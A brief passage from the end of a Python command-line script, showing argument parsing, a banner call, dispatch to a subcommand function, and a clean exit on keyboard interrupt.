    a = ap.parse_args()
    banner()
    return a.fn(a)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\ninterrupted")
        sys.exit(130)